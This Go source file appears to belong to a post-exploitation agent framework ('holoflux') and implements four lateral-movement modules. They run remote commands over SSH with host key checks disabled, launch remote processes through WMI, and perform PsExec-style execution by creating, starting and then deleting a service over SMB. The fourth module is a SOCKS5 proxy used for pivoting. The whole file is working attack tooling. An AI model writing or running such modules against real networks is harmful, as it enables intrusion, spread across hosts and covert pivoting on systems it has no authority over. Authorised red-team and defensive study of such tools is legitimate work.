package lateral

import (
	"fmt"
	"io"
	"net"
	"os/exec"
	"strings"
	"sync"

	"holoflux/core"
)

func init() {
	core.Register(&SSHExec{})
	core.Register(&WMIExec{})
	core.Register(&SMBExec{})
	core.Register(&Proxy{})
}

// ── 1. SSHExec — SSH remote command execution ───────────────────────────────

type SSHExec struct{ ctx *core.AgentContext }

func (s *SSHExec) Name() string             { return "ssh_exec" }
func (s *SSHExec) Category() string          { return "lateral" }
func (s *SSHExec) Tags() []string            { return []string{"lateral", "linux", "ssh"} }
func (s *SSHExec) Platform() []string        { return []string{"*"} }
func (s *SSHExec) RequiresPrivilege() string { return "none" }
func (s *SSHExec) RiskLevel() int            { return 4 }
func (s *SSHExec) Dependencies() []string    { return nil }
func (s *SSHExec) Init(ctx *core.AgentContext) error { s.ctx = ctx; return nil }
func (s *SSHExec) Cleanup() error                    { return nil }

func (s *SSHExec) Options() []core.Option {
	return []core.Option{
		{Name: "HOST", Type: "address", Required: true, Description: "target hostname or IP"},
		{Name: "USER", Type: "string", Required: true, Description: "SSH username"},
		{Name: "COMMAND", Type: "string", Required: true, Description: "command to execute on remote host"},
		{Name: "KEYFILE", Type: "path", Required: false, Description: "path to SSH private key"},
		{Name: "PORT", Type: "port", Required: false, Default: "22", Description: "SSH port"},
	}
}

func (s *SSHExec) Execute(args map[string]string) (core.Result, error) {
	host := args["HOST"]
	user := args["USER"]
	command := args["COMMAND"]
	port := "22"
	if p, ok := args["PORT"]; ok && p != "" {
		port = p
	}

	sshArgs := []string{
		"-o", "StrictHostKeyChecking=no",
		"-o", "BatchMode=yes",
		"-p", port,
	}
	if keyfile, ok := args["KEYFILE"]; ok && keyfile != "" {
		sshArgs = append(sshArgs, "-i", keyfile)
	}
	sshArgs = append(sshArgs, fmt.Sprintf("%s@%s", user, host), command)

	out, err := exec.Command("ssh", sshArgs...).CombinedOutput()
	if err != nil {
		return core.Result{
			Success: false,
			Output:  string(out),
			Error:   fmt.Sprintf("ssh exec failed: %v", err),
		}, nil
	}
	return core.Result{Success: true, Output: string(out)}, nil
}

// ── 2. WMIExec — WMI remote execution (Windows) ────────────────────────────

type WMIExec struct{ ctx *core.AgentContext }

func (w *WMIExec) Name() string             { return "wmi_exec" }
func (w *WMIExec) Category() string          { return "lateral" }
func (w *WMIExec) Tags() []string            { return []string{"lateral", "windows", "admin"} }
func (w *WMIExec) Platform() []string        { return []string{"windows"} }
func (w *WMIExec) RequiresPrivilege() string { return "admin" }
func (w *WMIExec) RiskLevel() int            { return 4 }
func (w *WMIExec) Dependencies() []string    { return nil }
func (w *WMIExec) Init(ctx *core.AgentContext) error { w.ctx = ctx; return nil }
func (w *WMIExec) Cleanup() error                    { return nil }

func (w *WMIExec) Options() []core.Option {
	return []core.Option{
		{Name: "HOST", Type: "address", Required: true, Description: "target hostname or IP"},
		{Name: "COMMAND", Type: "string", Required: true, Description: "command to execute via WMI"},
		{Name: "USER", Type: "string", Required: false, Description: "remote username (DOMAIN\\user)"},
		{Name: "PASSWORD", Type: "string", Required: false, Description: "remote password", Group: "advanced"},
	}
}

func (w *WMIExec) Execute(args map[string]string) (core.Result, error) {
	host := args["HOST"]
	command := args["COMMAND"]

	wmicArgs := []string{"/node:" + host}
	if user, ok := args["USER"]; ok && user != "" {
		wmicArgs = append(wmicArgs, "/user:"+user)
	}
	if pass, ok := args["PASSWORD"]; ok && pass != "" {
		wmicArgs = append(wmicArgs, "/password:"+pass)
	}
	wmicArgs = append(wmicArgs, "process", "call", "create", command)

	out, err := exec.Command("wmic", wmicArgs...).CombinedOutput()
	if err != nil {
		return core.Result{
			Success: false,
			Output:  string(out),
			Error:   fmt.Sprintf("wmi exec failed: %v", err),
		}, nil
	}

	output := string(out)
	success := strings.Contains(output, "ReturnValue = 0")
	res := core.Result{Success: success, Output: output}
	if !success {
		res.Error = "WMI process creation returned non-zero or unexpected output"
	}
	return res, nil
}

// ── 3. SMBExec — PsExec-style SMB execution (Windows) ───────────────────────

type SMBExec struct{ ctx *core.AgentContext }

func (s *SMBExec) Name() string             { return "smb_exec" }
func (s *SMBExec) Category() string          { return "lateral" }
func (s *SMBExec) Tags() []string            { return []string{"lateral", "windows", "admin", "intrusive"} }
func (s *SMBExec) Platform() []string        { return []string{"windows"} }
func (s *SMBExec) RequiresPrivilege() string { return "admin" }
func (s *SMBExec) RiskLevel() int            { return 4 }
func (s *SMBExec) Dependencies() []string    { return nil }
func (s *SMBExec) Init(ctx *core.AgentContext) error { s.ctx = ctx; return nil }

func (s *SMBExec) Options() []core.Option {
	return []core.Option{
		{Name: "HOST", Type: "address", Required: true, Description: "target hostname or IP"},
		{Name: "COMMAND", Type: "string", Required: true, Description: "command to execute on remote host"},
		{Name: "USER", Type: "string", Required: false, Description: "remote username"},
		{Name: "PASSWORD", Type: "string", Required: false, Description: "remote password", Group: "advanced"},
		{Name: "SHARE", Type: "string", Required: false, Default: "ADMIN$", Description: "remote share name"},
	}
}

func (s *SMBExec) Execute(args map[string]string) (core.Result, error) {
	host := args["HOST"]
	command := args["COMMAND"]
	share := "ADMIN$"
	if sh, ok := args["SHARE"]; ok && sh != "" {
		share = sh
	}

	unc := fmt.Sprintf(`\\%s\%s`, host, share)
	svcName := "HoloSvc"

	// Step 1: establish SMB connection via net use
	netArgs := []string{"use", unc}
	if pass, ok := args["PASSWORD"]; ok && pass != "" {
		netArgs = append(netArgs, pass)
	}
	if user, ok := args["USER"]; ok && user != "" {
		netArgs = append(netArgs, "/user:"+user)
	}

	if out, err := exec.Command("net", netArgs...).CombinedOutput(); err != nil {
		return core.Result{
			Success: false,
			Output:  string(out),
			Error:   fmt.Sprintf("net use failed: %v", err),
		}, nil
	}

	// Step 2: create remote service
	remote := fmt.Sprintf(`\\%s`, host)
	scCreate := []string{remote, "create", svcName, "binPath=", command, "start=", "demand"}
	if out, err := exec.Command("sc", scCreate...).CombinedOutput(); err != nil {
		exec.Command("net", "use", unc, "/delete", "/y").Run()
		return core.Result{Success: false, Output: string(out), Error: fmt.Sprintf("sc create failed: %v", err)}, nil
	}

	// Step 3: start service and query result
	startOut, _ := exec.Command("sc", remote, "start", svcName).CombinedOutput()
	queryOut, _ := exec.Command("sc", remote, "query", svcName).CombinedOutput()

	var sb strings.Builder
	sb.WriteString("=== SERVICE START ===\n")
	sb.Write(startOut)
	sb.WriteString("\n=== SERVICE QUERY ===\n")
	sb.Write(queryOut)

	// Cleanup: delete service and disconnect share
	exec.Command("sc", remote, "delete", svcName).Run()
	exec.Command("net", "use", unc, "/delete", "/y").Run()

	return core.Result{Success: true, Output: sb.String()}, nil
}

func (s *SMBExec) Cleanup() error { return nil }

// ── 4. Proxy — SOCKS5 proxy / port forwarder (pure Go, no exec) ─────────────

type Proxy struct {
	ctx      *core.AgentContext
	listener net.Listener
	mu       sync.Mutex
	done     chan struct{}
}

func (p *Proxy) Name() string             { return "proxy" }
func (p *Proxy) Category() string          { return "lateral" }
func (p *Proxy) Tags() []string            { return []string{"lateral", "proxy", "safe"} }
func (p *Proxy) Platform() []string        { return []string{"*"} }
func (p *Proxy) RequiresPrivilege() string { return "none" }
func (p *Proxy) RiskLevel() int            { return 2 }
func (p *Proxy) Dependencies() []string    { return nil }

func (p *Proxy) Options() []core.Option {
	return []core.Option{
		{Name: "LISTEN_ADDR", Type: "string", Required: false, Default: "127.0.0.1:1080",
			Description: "address:port to listen on"},
		{Name: "TYPE", Type: "string", Required: false, Default: "socks5",
			Description: "proxy type (socks5)"},
	}
}

func (p *Proxy) Init(ctx *core.AgentContext) error { p.ctx = ctx; return nil }

func (p *Proxy) Execute(args map[string]string) (core.Result, error) {
	addr := "127.0.0.1:1080"
	if a, ok := args["LISTEN_ADDR"]; ok && a != "" {
		addr = a
	}

	ln, err := net.Listen("tcp", addr)
	if err != nil {
		return core.Result{Success: false, Error: fmt.Sprintf("listen failed: %v", err)}, nil
	}

	p.mu.Lock()
	p.listener = ln
	p.done = make(chan struct{})
	p.mu.Unlock()

	go p.acceptLoop(ln)

	return core.Result{
		Success: true,
		Output:  fmt.Sprintf("SOCKS5 proxy listening on %s", addr),
	}, nil
}

func (p *Proxy) acceptLoop(ln net.Listener) {
	for {
		conn, err := ln.Accept()
		if err != nil {
			select {
			case <-p.done:
				return
			default:
			}
			continue
		}
		go p.handleSOCKS5(conn)
	}
}

// handleSOCKS5 implements a minimal RFC 1928 SOCKS5 CONNECT handler.
func (p *Proxy) handleSOCKS5(conn net.Conn) {
	defer conn.Close()

	// 1. Greeting: client sends VER NMETHODS METHODS...
	buf := make([]byte, 258)
	n, err := conn.Read(buf)
	if err != nil || n < 3 || buf[0] != 0x05 {
		return
	}
	conn.Write([]byte{0x05, 0x00}) // no-auth

	// 2. Request: VER CMD RSV ATYP DST.ADDR DST.PORT
	n, err = conn.Read(buf)
	if err != nil || n < 7 {
		return
	}
	if buf[1] != 0x01 { // only CONNECT
		conn.Write([]byte{0x05, 0x07, 0x00, 0x01, 0, 0, 0, 0, 0, 0})
		return
	}

	var target string
	switch buf[3] {
	case 0x01: // IPv4
		if n < 10 { return }
		target = fmt.Sprintf("%d.%d.%d.%d:%d", buf[4], buf[5], buf[6], buf[7], int(buf[8])<<8|int(buf[9]))
	case 0x03: // Domain
		dlen := int(buf[4])
		if n < 5+dlen+2 { return }
		target = fmt.Sprintf("%s:%d", string(buf[5:5+dlen]), int(buf[5+dlen])<<8|int(buf[5+dlen+1]))
	case 0x04: // IPv6
		if n < 22 { return }
		target = fmt.Sprintf("[%s]:%d", net.IP(buf[4:20]), int(buf[20])<<8|int(buf[21]))
	default:
		conn.Write([]byte{0x05, 0x08, 0x00, 0x01, 0, 0, 0, 0, 0, 0})
		return
	}

	// 3. Connect to target
	remote, err := net.Dial("tcp", target)
	if err != nil {
		conn.Write([]byte{0x05, 0x05, 0x00, 0x01, 0, 0, 0, 0, 0, 0})
		return
	}
	defer remote.Close()
	conn.Write([]byte{0x05, 0x00, 0x00, 0x01, 0, 0, 0, 0, 0, 0}) // success

	// 4. Bidirectional relay
	var wg sync.WaitGroup
	wg.Add(2)
	cp := func(dst, src net.Conn) { defer wg.Done(); io.Copy(dst, src) }
	go cp(remote, conn)
	go cp(conn, remote)
	wg.Wait()
}

func (p *Proxy) Cleanup() error {
	p.mu.Lock()
	defer p.mu.Unlock()
	if p.done != nil {
		close(p.done)
	}
	if p.listener != nil {
		return p.listener.Close()
	}
	return nil
}
